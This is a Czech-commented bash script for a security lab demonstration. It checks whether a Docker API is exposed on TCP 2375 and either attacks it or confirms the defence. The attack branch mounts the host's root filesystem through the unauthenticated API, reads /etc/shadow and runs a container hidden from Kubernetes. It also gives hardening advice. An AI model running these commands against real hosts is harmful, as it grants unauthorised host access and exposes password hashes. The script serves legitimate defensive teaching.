#!/usr/bin/env bash
# 09 — AC9 + AC17: TeamTNT vektor (Docker API na VM2) A JEHO OBRANA v jednom skriptu.
# Podle AKTUÁLNÍHO stavu Docker API na VM2 ukáže jednu ze dvou REÁLNÝCH větví:
#   A) API vystavené na TCP 2375 (daemon.json/systemd špatně) → ÚTOK: čtení FS
#      hostitele + kontejner spuštěný MIMO Kubernetes (kubectl ho nevidí).
#   B) API zavřené (jen unix socket) → OBRANA: připojení na 2375 reálně SELŽE.
# Během prezentace přepínáš stav ručně na VM2 (systemd override / daemon.json +
# restart docker) a skript spustíš znovu → ukážeš obě větve.
#
# BEZPEČNOST: vše běží jen proti VLASTNÍ laboratorní VM2. Žádný malware, žádná těžba.
# Čteme vlastní /etc/shadow jen jako důkaz expozice host FS.
set -euo pipefail
source "$(dirname "$0")/lib.sh"
source "$(dirname "$0")/env.sh" 2>/dev/null || true
# kubectl je volitelný (jen pro důkaz, že kontejner není v evidenci Kubernetes):
if ! command -v kubectl >/dev/null 2>&1 && command -v k3s >/dev/null 2>&1; then
  kubectl() { k3s kubectl "$@"; }
fi

DOCKER_NODE_HOST="${DOCKER_NODE_HOST:-${DOCKER_NODE_IP:-}}"
DOCKER_API_PORT="${DOCKER_API_PORT:-2375}"
MARKER="teamtnt-demo"   # název sladěný s teardown.sh → automatický úklid
DH="tcp://${DOCKER_NODE_HOST}:${DOCKER_API_PORT}"

[[ -z "$DOCKER_NODE_HOST" ]] && {
  bad "DOCKER_NODE_HOST není v env.sh → nastav IP VM2 (a volitelně DOCKER_API_PORT) a spusť znovu."
  exit 1
}

say "Scénář (AC9/AC17 / TeamTNT): Docker API na VM2 = ${C_BLD}${DOCKER_NODE_HOST}:${DOCKER_API_PORT}${C_RST}."
say "Podle stavu daemon.json/systemd uvidíš ÚTOK (API vystavené) nebo OBRANU (API zavřené)."
pause

echo
say "1) Detekce stavu API (curl /version, timeout 3s):"
echo "\$ curl -fsS -m 3 http://${DOCKER_NODE_HOST}:${DOCKER_API_PORT}/version"
if curl -fsS -m 3 "http://${DOCKER_NODE_HOST}:${DOCKER_API_PORT}/version" >/dev/null 2>&1; then
  API_OPEN=1; bad "Docker API je OTEVŘENÉ a bez autentizace — kdokoli na síti ho ovládá."
else
  API_OPEN=0; good "Docker API neodpovídá (zavřené/filtrované)."
fi
pause

if [[ "$API_OPEN" == "1" ]]; then
  # ============ VĚTEV A: daemon.json ŠPATNĚ → ÚTOK ============
  if ! command -v docker >/dev/null 2>&1; then
    bad "Docker klient tu není pro plný exploit, ale API je už prokazatelně vystavené (curl /version prošel)."
    bad "Na stroji s docker klientem by útočník spustil: docker -H $DH run -v /:/host …"
    exit 1
  fi
  echo
  say "2a) ÚTOK — přes OTEVŘENÉ API spustíme kontejner s mountem / VM2 a přečteme /etc/shadow:"
  echo "   (jen vlastní laboratorní VM — důkaz, že API = plný přístup k FS hostitele)"
  run docker -H "$DH" run --rm -v /:/host:ro ${IMG_TOOLS} sh -c 'head -n 3 /host/etc/shadow'
  bad "Čtení /etc/shadow hostitele bez jakéhokoli oprávnění v Kubernetes."
  pause

  echo
  say "2b) Kontejner spuštěný MIMO Kubernetes — Docker ho vidí, kubectl NE:"
  docker -H "$DH" rm -f "$MARKER" >/dev/null 2>&1 || true
  run docker -H "$DH" run -d --name "$MARKER" ${IMG_TOOLS} sleep 300
  echo
  say "   Docker na VM2 ho VIDÍ:"
  run docker -H "$DH" ps --filter "name=$MARKER" --format '   {{.Names}}  {{.Image}}  {{.Status}}'
  echo
  say "   Kubernetes '$MARKER' NEzná (projdi celý výpis):"
  if kubectl get pods -A >/dev/null 2>&1; then
    run kubectl get pods -A -o wide | grep "$MARKER" && bad "neočekávané — '$MARKER' je vidět?!" \
      || good "kubectl '$MARKER' nezná → kontejner běží mimo veškerý dohled a RBAC/PSA Kubernetes."
  else
    warn "kubectl tu není dostupné → neviditelnost ověř na VM1:  kubectl get pods -A | grep $MARKER"
  fi
  docker -H "$DH" rm -f "$MARKER" >/dev/null 2>&1 || true
  pause

  echo
  bad "ZRANITELNÉ: daemon.json/systemd vystavuje 2375 → útočník obešel celý Kubernetes."
  warn "Oprava na VM2: v /etc/docker/daemon.json nech jen unix socket (+ userns-remap,"
  warn "no-new-privileges, icc:false), zavři 2375 na firewallu, restartuj docker."
  warn "Pak spusť skript znovu → uvidíš větev OBRANA."
else
  # ============ VĚTEV B: daemon.json OK → OBRANA ============
  echo
  say "2) OBRANA — ověříme, že postup z větve A se na 2375 vůbec NEPŘIPOJÍ:"
  expect_fail "Docker API $DH (curl /version)" -- \
    curl -fsS -m 3 "http://${DOCKER_NODE_HOST}:${DOCKER_API_PORT}/version"
  if command -v docker >/dev/null 2>&1; then
    expect_fail "docker -H $DH info" -- docker -H "$DH" -l error info
  fi
  pause

  echo
  good "BEZPEČNÉ: Docker API není vystavené → útok z větve A (docker -H tcp://…:2375) selže."
  good "Doporučený /etc/docker/daemon.json: jen unix socket + userns-remap + no-new-privileges + icc:false."
fi

echo
warn "POINTA (návaznost na A): RBAC, PSA ani NetworkPolicy tento vektor NEŘEŠÍ —"
warn "útočník obchází celou řídicí vrstvu Kubernetes přes runtime hostitele."
warn "Obrana proto musí být i na hostiteli (Docker na VM2) — dvě vrstvy zabezpečení."
